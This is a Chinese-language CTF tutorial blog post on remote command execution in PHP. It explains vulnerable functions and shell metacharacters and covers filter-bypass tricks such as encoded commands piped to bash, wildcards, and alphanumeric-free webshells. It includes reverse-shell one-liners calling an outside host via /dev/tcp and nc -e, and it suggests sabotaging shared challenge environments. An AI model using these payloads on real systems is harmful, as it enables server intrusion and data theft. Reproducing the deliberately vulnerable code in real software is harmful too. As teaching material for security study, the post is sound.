---
publishDate: 2026-11-28
title: rce基础篇
tags:
  - 基础漏洞
draft: false
comment: false
category: 网络安全
---
通常情况下，在开发者使用一些执行命令函数且未对用户输入的数据进行安全检查时，可以注入恶意的命令，使整台服务器处于危险中。

在CTF中，命令执行一般发生在远程，故被称为远程命令执行，即RCE（Remote Command Exec），也被称为RCE（RemoteCode Exec）。

作为一名CTFer，命令执行的用途如下：①技巧型直接获取flag；②进行反弹Shell，然后进入内网的大门；③利用出题人对权限的控制不严格，对题目环境拥有控制权，导致其他队伍选手无法解题，这样在时间上会占一定优势。

## 1. RCE漏洞原理

举个最直观的例子：

```php
<?php
$ip = $_GET['ip'];  // 用户输入 127.0.0.1
$output = shell_exec("ping -c 4 " . $ip);  
echo $output; 
?>
```

如果攻击者输入 `127.0.0.1 ; cat /etc/passwd`，那么真正执行的命令就变成：

```
ping -c 4 127.0.0.1 ; cat /etc/passwd
```

分号 `;` 是 Shell 的命令连接符，所以`ping -c 4 127.0.0.1` 和`cat /etc/passwd` 两个命令都会执行。

看到什么函数能想到和rce有关？

如果注入“;”字符就可以造成命令注入呢？类似的还有其他什么字符吗？  

命令注入就是通过注入一些特殊字符，改变原本的执行意图，从而执行攻击者指定的命令。RCE 漏洞的基本玩法就是利用这些符号把攻击者的命令插入到原有的命令字符串中。

## 2. php函数

 需要关注 1需要传入哪些参数，2能否直接回显。

#### PHP 调用操作系统命令

##### system()

参数 `system(string $command，int &$result_code)`  ：第一个必填 要执行的系统命令；用来接收命令执行完毕后的退出状态码（通常 `0` 代表命令执行成功，非 `0` 代表执行出错）

命令执行的结果直接输出页面或终端；

`$result` 接收命令输出的最后一行，作为函数返回值。失败返回false

（函数的返回值跟函数本身输出一个字符串是两件事情，C语言学了应该能明白）

```php
<?php
system("whoami");  //www-data
$result = system("whoami"); 
echo "<br>PHP返回值：";
var_dump($result);  // string(8) "www-data"
?>
```

##### shell_exec()

shell_exec(string $command)

执行命令，不会直接输出内容，需要配合 `echo` 或 `print_r` 把结果显示出来；

返回完整标准输出字符串；

没有输出或发生错误时可能返回 NULL，无法建立管道时可能返回 false，不能只凭 NULL 判断命令执行失败。

```php
<?php
$result = shell_exec("id");
echo $result;   //www-data
print_r($result);   
?>
```

##### exec()

参数 `exec(string $command, array &$output, int &$result_code)`    1必 2数组

执行命令，不能直接输出内容；函数返回值只返回命令结果的最后一行内容，配合 echo；

或者用第二个参数接收全部输出行；

```php
<?php
$result = exec("whoami");
echo $result;
?>
```

```php
<?php
exec("whoami", $output); 
print_r($output);  // Array([0] => www-data)
?>
```

##### passthru()

`passthru(string $command, int &$result_code)`  和system()类似；

执行命令，直接输出全部原始结果；特别适合输出二进制数据（如图片）

没有有效返回值（成功时返回 `null`，失败时返回 `false`）

```php
<?php
passthru("whoami");  // www-data
?>
```

思考：如果禁用了所有这些系统命令执行函数，那该怎么办呢？

#### PHP 动态执行代码、动态调用函数

这些函数会把输入代码块语句块直接执行的；

##### eval()

eval(string $code) 

只负责把字符串当成 PHP 代码去执行，它本身不会自动输出内容；**记得加分号！**

```php
<?php
$code = 'echo "Hello World";';
eval($code); // Hello World
?>
```

##### assert()

断言函数。这个函数原本的作用是断言，也就是检查一个条件是否成立(为true)，如果不成立(为false)，程序就会抛出 AssertionError异常并中断。这在日常开发中用于调试。

```php
<?php
$age = 22;
assert($age >= 18);  //如果 $age 小于18，程序报错
echo "条件成立";
?>
```

在PHP7.2之前的版本，assert函数存在一个特性:如果传入的参数是一个字符串，PHP会把它当作PHP代码来执行(效果等同于 eval())，一旦参数可控就会导致任意代码执行。

```php
<?php
$cmd = $_GET['cmd'];
assert($cmd);   // 传入?cmd=system('whoami'); 即可执行系统命令
?>
```

##### call_user_func()

动态回调。用于调用函数，第一个参数是函数名(字符串形式)，第二个参数是函数参数。

```php
<?php
function sayHello($name) {
    echo "Hello, $name!";
}

call_user_func('sayHello', 'World'); // 输出: Hello, World!
call_user_func('system','whoami'); //输出whoami的内容
call_user_func('phpinfo');  //执行phpinfo
```

call_user_func_array()、array_map() 等等利用方式类似，大家自行学习。

## 3. 特殊字符

在命令注入中通常需要注入多条命令来扩大危害。

linux下的

| 分类       | 特殊字符      | 名称    | 作用                                     |
|:-------- |:--------- |:----- |:-------------------------------------- |
| **命令拼接** | `;`       | 分号    | 顺序执行，前一条成功或失败都继续执行                     |
|          | `&&`      | 逻辑与   | 前一条命令成功，才执行后一条                         |
|          | `\|\|`      |逻辑或       |前一条命令失败，才执行后一条 |
|          | `&`       | 后台执行符 | Linux 中让前一条命令在后台运行                     |
|          | `\|`          | 管道符 (Pipe)      | 让左边的输出结果作为右边指令的输入|
| **命令替换** | `$()`     | 命令替换  | 先执行括号中的命令，再将结果(字符串形式)代入外层命令            |
|          | `` ` ` `` | 反引号   | 与 `$()` 类似，用于命令替换                      |
| **引号**   | `''`      | 单引号   | 将其中内容作为普通字符串处理                         |
|          | `""`      | 双引号   | 保留大部分字符的字面含义，但仍允许变量和命令替换（如 `$()` 或反引号） |
| **转义字符** | `\`       | 反斜杠   | 通过转义字符取消某个字符的特殊意义                      |

```php
echo A ; echo B
echo A && echo B
false || echo B
sleep 10 &
whoami | wc -c
echo $(whoami)
echo `whoami`
echo '$(whoami)'
echo "$(whoami)"
echo "`whoami`"
```

windows下：

| 分类        | 特殊字符     | 名称          | 作用                                         |
|:--------- |:-------- |:----------- |:------------------------------------------ |
| **命令拼接**  | `&`      | 顺序执行符       | 无论前一条成功或失败都继续执行                            |
|           | `&&`     | 逻辑与         | 前一条命令成功，才执行后一条                             |
|          | `\|\|`      |逻辑或       |前一条命令失败，才执行后一条 |
|          | `\|`          | 管道符 (Pipe)      | 让左边的输出结果作为右边指令的输入|
| **命令替换**  | `for /f` | 循环解析        | CMD 无 `$()`，常借此执行命令并提取输出结果                 |
|           | `$()`    | 子表达式        | 仅在 PowerShell 下生效，用法与 Linux 命令替换相同         |
| **换行符**   | `%0a`    | 换行符 (LF)    | URL 编码的 LF，部分解析场景下可换行执行新命令                 |
|           | `%0d%0a` | 回车换行 (CRLF) | Windows 标准换行符，常用于 Web 传参换行注入               |
| **引号与转义** | `""`     | 双引号         | 包裹含空格路径，仍解析 `%变量%`；常用于拆分绕过（CMD 不认单引号 `''`） |
|           | `^`      | 脱字符         | CMD 特有，转义后一个字符，常用于拆分命令关键字绕过过滤              |

```php
echo A & echo B
echo A && echo B
nonexistent_cmd || echo B
whoami | findstr /i "admin"
for /f %i in ('whoami') do echo %i
w"h"o"a"mi
echo "%USERNAME%"
:: ^ (脱字符)：插入命令中不影响执行，常用来绕过 WAF 关键字检测
w^h^o^a^m^i
```

这里注意题目环境，如果靶场是windows，分隔符不能用; 用&  ，读文件时要cat换成type……

## 4. rce的绕过和一些技巧

### 空格绕过

```php
$pattern = '/\x20/';
if (!preg_match($pattern, $cmd)) {
    system($cmd);
}
$pattern = '/\x20|\x09/';
```

常用绕过方式

```Plain
1. url编码：%09(Tab)  %20(space)
2. $IFS：一个环境变量，叫做内部字段分隔符，可以代替空格使用；${IFS}，$IFS$9 (系统shell进程第九个参数的持有者，始终是空字符串)
3. {cat,/flag}：花括号展开成 `cat /flag`； bash -c '{cat,/flag}' bash独有功能
4. <,> ：重定向字符，< 输入重定向 cat</flag，把<后面跟的文件取代键盘作为新的输入设备；> 输出重定向 cat /flag > 1.txt
```

### 编码绕过

命令编码 ->编码后的字符串 (绕过对一些关键字的过滤)->提交到目标靶机 ->解码指令读取命令 -> 执行命令

```php
$pattern = '/flag|php|cat|shell/i';
```

绕过

```markdown
1. base64绕过： 
    cat /flag  -> Y2F0IC9mbGFn 
    echo Y2F0IC9mbGFn | base64 -d | bash  # | 管道符，把Y2D0...作为输入给base64解码，再把解码后的内容作为输入给bash去执行命令
    `echo Y2F0IC9mbGFn | base64 -d`
    $(echo Y2F0IC9mbGFn | base64 -d)
    ?cmd=passthru("echo Y2F0IC9mbGFn | base64 -d")
2. Hex编码 纯16进制ASCII码 一串数字
    cat /flag  -> 636174202f666c6167
    echo 636174202f666c6167 | xxd -r -p | bash   # xxd -r -p解码还原
3. shellcode编码 \x开头的16进制转义
   cat /flag  -> \x63\x61\x74\x20\x2f\x66\x6c\x61\x67
   printf "\x63\x61\x74\x20\x2f\x66\x6c\x61\x67" | bash  # 用printf把\x开头的16进制转义字符解析还原
```

写法和解码工具不同；

Linux 里的 `xxd` 命令专门处理十六进制，加上 `-r`（reverse 逆向还原）和 `-p`（plain 纯文本流格式），就能把一长串 16 进制数字还原回原本的命令字符串

\x  前缀，Linux 自带的 `printf` 命令（或者 `echo -e`）原生就能认出来，直接把双引号里的 `\x63\x61...` 翻译还原成  cat /flag

### 通配符绕过

```Plain
*：匹配零个或者多个字符 如："*.txt"表示匹配所有.txt结尾的文件
?：匹配单个字符 如："fla????"就可以匹配"flag.txt"，"flag1234"等等
[]：匹配方括号内的任意单个字符 如："fl[a-c]g"则匹配"flag","flbg","flcg"
[^]：匹配不在方括号内的任意一个字符
{}：匹配大括号内的任意一个字符串 如："fl{abc,def}g"匹配"flabcg","fldefg"
```

```php
$pattern = '/flag|cat/i';
$pattern = '/flag|cat|\*|\?/i';
$pattern = '/flag|cat|\*|\?|\[|\]/i';
```

绕过

```markdown
1. * 字符代表任意数量的字符(0个或多个)
    cat /f*             //匹配以 f 开头的文件
2. ? 字符代表任意单个字符
    cat /fl?g            
3. [] 匹配方括号内的任意单个字符 [0-9]
   {a,b} 括号内逗号分隔的内容逐一展开组合
    c[a]t /fl{a,b}g   //  cat /flag   cat /flbg 
4. "" / '' 空引号拼接
    ca""t /fl''ag 
    c"a"t /f'l'ag     //Shell解析时会自动剥离成对的空引号，前后字符无缝贴合
5. \ 反斜杠转义 普通字母前加 \ 仍代表该字母本身
    ca\t /fl\ag          
```

PHP 正则检查的是原始纯文本。它看到的是 `ca""t`（5 个字符）和 `/fl''ag`（7 个字符），因为中间被引号打断了，找不到连续的 `cat` 和 `flag`，直接放行。

Shell 解析时 会把成对引号 `""` 或 `''` 全部脱掉

### 变量拼接绕过

正则

```php
preg_match("/.*f.*l.*a.*g.*/", $ip)
```

绕过

```Bash
a=s;b=l;$b$a;    #执行ls
a=ag;b=fl;cat /$b$a  #注意等号两边不能加空格，加了空格，Bash 会以为 a 是一条命令
a=fl;cat /${b}ag 
```

Linux支持用分号分割多个语句，用$a获取变量，跟php很像，它的单双引号的功能也跟php一样

变量后面紧跟普通字母时要用大括号 `{}` 隔开：比如想拼出 `flag`，如果写了 `$b`（值为 `fl`）后面直接接 `ag`，写成 `cat /$bag` 会出错——因为 Shell 会去找一个叫 `bag` 的变量；这时写成 `cat /${b}ag` 就能明确界限。

### 环境变量拼接

环境变量：Linux 系统运行起来后，默认会在后台存一堆“全局变量”（比如当前路径、语言设置、系统目录等），在命令行敲 `env` 就能全看出来，用 `$变量名` 就能直接取它的值。

比如这里是我获得的一个环境变量：`LANG=en_US.UTF-8`  使用`${变量名，起始位置，长度}` 用这个环境变量截取出我想要的字符。

`${LANG:5:1}`，表示从第5个字符开始截取1个字符

可以用前缀/后缀匹配删除来截取想要的字符，`#` 删前，`%` 删后，单写就是只匹配一次，双写就是尽可能多匹配

```Bash
string="Hello,World!";
echo ${string#Hello,}  # 输出:World!
echo ${string##*o}  # 输出:rld!
echo ${string%!*}  # 输出: Hello,World
echo ${string%%,*}  # 输出: Hello
string="Hello,World";a=${string#Hello};b=${a%World};echo $b; #截取出逗号        
```

```php
$pattern = '/[\/\s]/';   // 过滤了 / 和 \s  ->从pwd里面取出/
// cat${IFS}${PWD:0:1}flag
```

### 环境变量注入

https://www.leavesongs.com/PENETRATION/how-I-hack-bash-through-environment-injection.html

如果能控制环境变量的值，会有很大的操作空间，比如劫持系统命令，具体看这个参考链接

### 执行无回显

ctf中，我们通常会遇到执行结果不在网页上显示的情况，我们可以把命令的结果输出到 Web 目录再访问。

```Bash
cat /flag > /var/www/html/o.txt
# 然后访问 http://localhost:8080/o.txt
```

反弹shell：让目标靶机主动连回你的机器 ，在自己机器上做命令执行；

```markdown
购买一个云服务器，在安全组里开启2333端口（可以自己随便选），然后输入下面的攻击者代码：
攻击者：nc -lvvp 2333   //netcat 监听端口连接端口 -l 监听 -v 显示详细信息 -p 端口号
然后在目标靶机执行受害者代码（IP换成你云服务器的公网IP和端口）
受害者：bash -i >& /dev/tcp/192.168.239.128/9999 0>&1  
```

原理可以看参考链接：[反弹shell汇总，看我一篇就够了-CSDN博客](https://blog.csdn.net/weixin_44288604/article/details/111740527)

### 无参数RCE

题目特征

```PHP
if(';' === preg_replace('/[^\W]+\((?R)?\)/', '', $_GET['star'])) {    
    eval($_GET['star']);
}  //只能传入此类型参数 a(b(c(d(e()))))
```

`\W` 表示非单词(字母数字下划线外)字符，加 `^` 取反表示一个/多个单词字符。

`(?R)` 是 PCRE 正则里的递归语法，代表“把整个正则表达式本身再套用一次”。

`?` 表示里面的递归部分可以出现 0 次或 1 次

#### http请求头

php7.3

```markdown
1. getallheaders():  获取所有http请求标头 
   print_r(getallheades()) //抓包
   eval(pos(getallheades()))  //显示第一项
   eval(end(getallheades()))  //显示最后一项

2. apache_request_headers()  适用于apache服务器
```

bp里修改请求头或者添加请求头 

```markdown
flag： system('ls');
system('nc xxx.xxx.xxx.xx -e \bin\bash');   //也可以进行shell反弹
```

#### 利用全局变量

php5/7 通过获取对方服务器上全局变量的内容，返回数组顺序为GET-->POST-->COOKIE-->FILES

```markdown
get_defined_vars()     返回所有已定义变量的值 数组形式
print_r(get_defined_vars()) 
print_r(pos(get_defined_vars()));&a=system('ls');  //使用&连接 配合其他函数使用
eval(end(pos(get_defined_vars()));&a=system('ls');
```

然后还有一些其他的方法 道理类似 大家自己去学习。

[无参数RCE绕过的详细总结（六种方法）_无参数的取反rce-CSDN博客](https://blog.csdn.net/2301_76690905/article/details/133808536)

### 无字母数字rce

```php
if(!preg_match('/[a-z0-9]/is',$_GET['shell'])) {
  eval($_GET['shell']);
}
```

核心是把非字母、数字的字符经过各种变换，最后能构造出a-z中任意一个字符，进而构造出php动态函数。

异或

如果a、b两个值不相同，则异或结果为1。如果a、b两个值相同，异或结果为0。

```php
'Z' 01011010  
'5' 00110101    //echo base_convert(bin2hex('5'),16,2)
'o' 01101111
```

```php
function o(){
    echo "hello,ctfer!";
}
$_ = "Z"^"5";
echo $_();
```

```php
<?php
function judge($c){ return !preg_match('/[a-z0-9]/is',$c); }

$target = 'assert';   

$s1 = $s2 = '';
for ($i=0; $i<strlen($target); $i++){
    $t = ord($target[$i]);
    foreach (array_merge(range(0x20,0x7e), range(0x80,0xff)) as $x){
        $y = $t ^ $x;
        if (judge(chr($x)) && judge(chr($y))){ $s1.=chr($x); $s2.=chr($y); break; }
    }
}
echo "s1 = $s1\n";
echo "s2 = $s2\n";
echo "异或还原: ".($s1^$s2)."\n";
```

php5

```php
// system($_POST['_'])
$_=('("((%-'^'[[[\\@@');   ; // $_='system';
$__='_'.('+/(('^'{`{|');  // $__='_POST';
$___=$$__; // $_POST
$_($___[_]); // system($_POST[_]); //然后post 提交命令 _=cat /flag
$_=('("((%-'^'[[[\@@');$___='_'.('+/(('^'{`{|');$____=$$___;$_($____[_]);
```

异或、取反、自增……

参考链接：

[一些不包含数字和字母的webshell | 离别歌](https://www.leavesongs.com/PENETRATION/webshell-without-alphanum.html)

[无字母数字webshell之提高篇 | 离别歌](https://www.leavesongs.com/PENETRATION/webshell-without-alphanum-advanced.html)
